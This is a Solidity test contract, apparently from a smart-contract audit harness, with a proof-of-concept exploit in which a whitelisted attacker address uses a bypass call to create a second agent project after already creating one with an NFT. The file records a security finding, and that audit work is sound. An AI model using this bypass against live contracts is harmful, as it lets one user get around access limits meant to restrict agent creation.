// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.addWhitelistAddress(attacker);

        bytes32 project1 = bytes32(uint256(1));
        bytes32 project2 = bytes32(uint256(2));

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(project1, "proposal1", address(0), "server", 1);
        assertTrue(req1 != bytes32(0), "first NFT agent creation failed");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            project2,
            "proposal2",
            address(0),
            "server",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgent", address(blueprint), data);
        assertTrue(ok, "second agent creation via whitelist failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), project2, "second project not recorded");
    }
}
